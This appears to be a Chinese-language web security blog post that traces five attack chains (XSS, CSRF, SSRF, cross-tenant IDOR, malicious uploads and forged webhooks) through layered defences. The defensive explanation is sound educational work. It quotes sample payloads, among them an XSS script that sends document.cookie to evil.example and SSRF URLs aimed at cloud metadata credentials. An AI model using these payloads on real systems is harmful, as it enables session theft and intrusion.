---
title: "端到端防禦實戰：在現代 Web 架構中追蹤五個真實攻擊鏈"
---

**你會學到：** 本系列每一層安全控制如何在五條真實 SaaS 攻擊鏈中協同運作、抽掉其中任何一層會發生什麼事、分散式故障下如何抉擇 fail-closed 與 fail-open，以及自動化 CI 測試如何端到端驗證整條防線。

單獨看每一個安全機制都很漂亮，但真實世界的攻擊者很少停在第一道鎖前——他們會把瀏覽器、邊緣、API、背景 worker 與資料庫之間的微小缺口串成一條攻擊鏈。以下是本系列建構的完整參考防禦堆疊：

![橫跨瀏覽器、邊緣、隧道、BFF、API、worker、儲存與可觀測性的端到端縱深防禦參考堆疊](diagram:end-to-end-defence-stack)

以下我們把**五個真實攻擊鏈**逐一走過[縱深防禦](/blog/defence-in-depth-three-stages)的三個階段——**第一階段（預防）**、**第二階段（即時攔截）**與**第三階段（偵測與回應）**——並檢視「抽掉其中一層會破在哪裡」。

---

## 攻擊 1：XSS（Cross-Site Scripting，跨站腳本）注入

- **攻擊手法：** 存進惡意專案名稱或傳入特製查詢字串，例如 `Acme"><script>fetch("https://evil.example/steal?c="+document.cookie);fetch("/api/projects/123",{method:"DELETE"})</script>`。
- **毫無防禦時：** 瀏覽器在你的網域內執行腳本，偷走 `localStorage` 裡的 token，或直接以受害者身分刪除專案。
- **第一階段（預防）：** React 自動跳脫純文字節點；JSON-LD 將 `<` 轉成 `\u003c`；ESLint／Semgrep 標記所有新增的 `dangerouslySetInnerHTML` 強制 review；CI 執行 Playwright XSS 探測測試與 OWASP ZAP（Zed Attack Proxy）被動掃描（見[從第一性原理看 XSS](/blog/xss-from-first-principles)）。
- **第二階段（即時攔截）：**
  - SSR（Server-Side Rendered）動態路由強制 [Strict CSP（Content Security Policy）](/blog/strict-csp-vs-allowlists) 的 `script-src 'nonce-<random>' 'strict-dynamic'`——攻擊者猜不到每次請求的隨機 nonce。
  - SSG（Static Site Generated）靜態路由強制 `script-src 'sha256-...' 'strict-dynamic'`——注入腳本的雜湊值不符。
  - Session 憑證放在 [BFF（Backend-for-Frontend）](/blog/cookies-tokens-and-bff) 後面的 `HttpOnly` cookie，`document.cookie` 讀不到。
- **第三階段（偵測與回應）：** 瀏覽器 CSP 違規回報（`report-to`）把後端原本看不到的攔截紀錄浮上檯面；事後檢討修補跳脫漏洞並補上 Playwright 回歸測試。
- **抽掉一層會怎樣：** 若第一階段出現未跳脫的 `dangerouslySetInnerHTML` 漏洞，Strict CSP 仍會擋下腳本執行。若連 CSP 也沒開，`HttpOnly` cookie 仍能阻止憑證被偷走離線重用，但攻擊者在分頁關閉前仍可透過該分頁呼叫 API。

---

## 攻擊 2：CSRF（Cross-Site Request Forgery，跨站請求偽造）

- **攻擊手法：** 誘騙已登入的受害者打開 `https://evil.example`，頁面自動送出隱藏 `<form method="POST">` 打向 `https://app.example.com/api/projects/123/delete`。
- **毫無防禦時：** 瀏覽器自動夾帶受害者的 session cookie，伺服器直接刪掉專案。
- **第一階段（預防）：** 設定檔強制 session cookie 帶上 `HttpOnly; Secure; SameSite=Lax`，且 CI 測試主動送出偽造的 `Origin: https://evil.example` 與 `Sec-Fetch-Site: cross-site` 標頭，斷言回傳 `403 Forbidden`（見 [CSRF、CORS 與 SameSite](/blog/csrf-cors-and-samesite)）。
- **第二階段（即時攔截）：** 瀏覽器在跨站狀態變更請求上扣留 `SameSite=Lax` cookie，*同時* BFF 代理層在請求進 API 前就會把不符的 `Sec-Fetch-Site`／`Origin` 以 `403` 擋下。不可逆刪除還要求精確的 JSON 確認字串（`{"confirmName": "Acme"}`），純 HTML 表單無法以 `application/json` 送出。
- **第三階段（偵測與回應）：** `boundary_rejected`（`csrf_cross_site`）日誌暴增時觸發 Grafana／Loki 告警，立刻區分是用戶端 bug 還是主動 CSRF 探測。
- **抽掉一層會怎樣：** 若同站點的相鄰子網域（如 `docs.example.com`）遭入侵，`SameSite=Lax` 會把它視為 same-site 而*照常送出* cookie。此時 BFF 的精確 `Origin` 白名單（僅允許 `https://app.example.com`）與 JSON 確認檢查仍能攔住偽造刪除。

---

## 攻擊 3：SSRF（Server-Side Request Forgery，伺服器端請求偽造）

- **攻擊手法：** 對 webhook 測試或網址預覽端點送入 `http://169.254.169.254/latest/meta-data/iam/security-credentials/`、`http://127.0.0.1:6379`、指向內網 IP 的 `302` 重新導向，或 DNS rebinding 網域。
- **毫無防禦時：** 後端變成內網跳板，讓攻擊者偷走雲端 IAM（Identity and Access Management）暫時憑證，或直接探測 Redis 與 PostgreSQL。
- **第一階段（預防）：** 統一使用強化的 `publicFetch` 函式：只允許 `http:`／`https:`、在建立 socket 連線當下解析並檢查目標 IP 是否落入私網／loopback／link-local 的 CIDR（Classless Inter-Domain Routing）網段、手動追蹤重導向，並限制逾時與位元組上限（見[防範 SSRF](/blog/preventing-ssrf)）。CI 逐一測試每個封鎖 CIDR 與重導向跳轉。
- **第二階段（即時攔截）：** `publicFetch` 在連線前直接中止 socket。就算被繞過，**IMDSv2（Instance Metadata Service version 2）** 會擋掉單純的 `GET` metadata 讀取、內網資料庫強制要求密碼驗證，且純對外連線隧道不暴露任何入站 HTTP 連接埠。
- **第三階段（偵測與回應）：** 被擋下的探測寫入 `boundary_rejected`（`ssrf_blocked_cidr`）結構化日誌；AWS CloudTrail 監控任何異常的 IAM 憑證使用。
- **抽掉一層會怎樣：** 若開發者不小心用了原生 `fetch()` 繞過 `publicFetch`，IMDSv2 仍能擋下即時的 AWS 憑證竊取，資料庫密碼也能攔住未驗證的 Redis／PostgreSQL 指令，同時對外日誌會暴露這個疏漏。

---

## 攻擊 4：跨租戶 IDOR 與竄改不可變歷史紀錄

- **攻擊手法：** 以 Tenant B 的合法帳號登入，把網址裡的 ID 換成 Tenant A 的 `project_id`／`version_id`／`token_id`，或對已發佈的不可變快照送出 `PATCH`／`DELETE`。
- **毫無防禦時：** Tenant B 讀取或刪除 Tenant A 的私密資料（OWASP API Security Top 10 #1），或靜默改寫歷史稽核紀錄。
- **第一階段（預防）：** 每條查詢一律帶上已驗證 session 的 `WHERE id = $1 AND tenant_id = $2`；PostgreSQL 採最小權限應用角色、搭配 RLS（Row-Level Security，資料列層級安全性）與不可變 trigger，僅透過範圍極窄的 `SECURITY DEFINER` 函式允許受控刪除（見[認證、授權與 IDOR](/blog/authn-authz-and-idor)與[資料庫層級完整性](/blog/database-level-integrity)）。CI 對每種資源都做跨租戶 `404` 測試與原生 SQL `UPDATE` 觸發拒絕測試。
- **第二階段（即時攔截）：** 外來租戶 ID 一律回傳 `404 Not Found`（防止 ID 列舉）；不可變快照的變更端點回傳 `405 Method Not Allowed`；資料庫 trigger 中止任何非法 `UPDATE`／`DELETE`；讀取物件儲存時驗證 SHA-256，發現竄改直接拒絕（`500`）。
- **第三階段（偵測與回應）：** 告警監控單一 `tenant_id` 的 `404` 探測尖峰與任何 `integrity_mismatch` 事件；演練過的 PITR（Point-in-Time Recovery）備份可在儲存或資料庫損毀時乾淨還原。
- **抽掉一層會怎樣：** 若某支新 API 忘記寫 `AND tenant_id = $2`，PostgreSQL RLS 仍會過濾掉其他租戶的資料列，不可變 trigger 也依然阻止靜默改寫歷史。

---

## 攻擊 5：惡意檔案上傳與偽造 Webhook

- **攻擊手法：**
  - 上傳改名成 `.png` 的可執行檔、夾帶 `<script>` 或外部 `<image href=...>` 的 SVG（Scalable Vector Graphics），或是 50,000 × 50,000 px 的解壓縮炸彈讓背景 worker 發生 OOM（Out-of-Memory）崩潰。
  - 直接對公開 webhook 端點送出偽造的付款或 Email 退信事件，意圖偽造付費升級或封鎖受害者信箱。
- **毫無防禦時：** Worker OOM 崩潰造成 DoS（Denial of Service，阻斷服務），原始 SVG 引發 Stored XSS，偽造 webhook 破壞帳務或帳號狀態。
- **第一階段（預防）：** 代理層限制上傳大小（10 MB）、API 檢查 magic bytes 並淨化 SVG、影像解碼器限制總像素數、檔案以 SHA-256 雜湊單寫儲存（見[處理不可信檔案上傳](/blog/handling-untrusted-uploads)）。Webhook 走獨立 API 路徑並以 `Idempotency-Key`／`event_id` 去重（見 [Webhook 安全](/blog/webhook-security)）。CI 測試偽裝可執行檔、惡意 SVG、錯誤簽章與缺少來源密鑰。
- **第二階段（即時攔截）：** 惡意檔案在寫入儲存前即遭退回；偽造 webhook 會被邊緣注入的 origin secret 標頭、原始位元組密碼學簽章驗證（HMAC（Hash-based Message Authentication Code）或 RSA）與重放時間窗攔下。重複投遞會撞上資料庫 `UNIQUE` 約束並安全忽略。
- **第三階段（偵測與回應）：** 告警監控 `boundary_rejected`（`invalid_origin_secret`、`invalid_webhook_signature`）、worker OOM 重啟與外寄退信暴增；排程對帳工作補抓服務中斷期間漏接的合法事件。
- **抽掉一層會怎樣：** 即使來源網址或 origin secret 標頭不慎外洩，對原始請求內容的密碼學簽章驗證依然會拒絕所有偽造 webhook。

---

## 韌性取捨：Fail Closed 與 Fail Open

在分散式系統中，網路分區與依賴逾時無可避免（正如 **CAP 定理（Consistency, Availability, and Partition Tolerance）** 所揭示）。每一道安全控制都必須明確定義「當依賴元件連不上時怎麼辦」：

- **Fail Closed（預設拒絕）：** 身分認證、租戶授權（`tenant_id` 範圍檢查）、webhook 簽章驗證與 SSRF IP 檢查必須一律 fail closed。在故障期間回傳 `503 Service Unavailable`，遠比放行未授權或跨租戶請求安全得多。
- **優雅降級（有界限的 Fail Open）：** 輔助型控制如分散式 Redis 速率限制計數器或非關鍵遙測，在 Redis 短暫失聯時可退回保守的本地記憶體限流，既避免快取抖動拖垮整個產品，仍維持基本的濫用上限。

## 總覽矩陣：三階段如何覆蓋每一種攻擊

| 攻擊 | 第一階段 · 預防（設計 + CI） | 第二階段 · 即時攔截 | 第三階段 · 偵測與回應 |
| --- | --- | --- | --- |
| **1. XSS** | 跳脫、JSON-LD `\u003c`、Playwright e2e、ZAP | Strict CSP（Nonce / Hash）+ `HttpOnly` cookie | CSP `report-to` 告警 + 修補與回歸測試 |
| **2. CSRF** | `SameSite=Lax`、跨站來源 e2e 測試 | 瀏覽器 `SameSite` + BFF `403` + JSON 確認 | `boundary_rejected`（`csrf_cross_site`）尖峰 |
| **3. SSRF** | `publicFetch` IP 檢查 + CIDR／重導向測試 | Socket IP 封鎖 + IMDSv2 + 私有網路 | SSRF 拒絕日誌 + CloudTrail IAM 監控 |
| **4. IDOR / 竄改** | `tenant_id` SQL、RLS／trigger、跨租戶 `404` e2e | `404`／`405` + DB trigger + SHA-256 讀取驗證 | `404` 尖峰與 `integrity_mismatch` + PITR 演練 |
| **5. 上傳 / Webhook** | Magic bytes、SVG 淨化、原始位元組簽章測試 | 大小／像素上限 + origin secret + HMAC／RSA + 去重 | 簽章／退信／OOM 告警 + 定期對帳 |

> [!PRINCIPLE] 核心原則
> 強韌的 Web 安全從來不是靠某一個聰明功能，而是靠無聊、獨立、可驗證的多層防線協同運作：在設計與 CI 階段預防漏洞、在每道邊界自動攔截（對認證與完整性一律 fail closed），並觀測每一層讓任何異常都不會靜默發生。
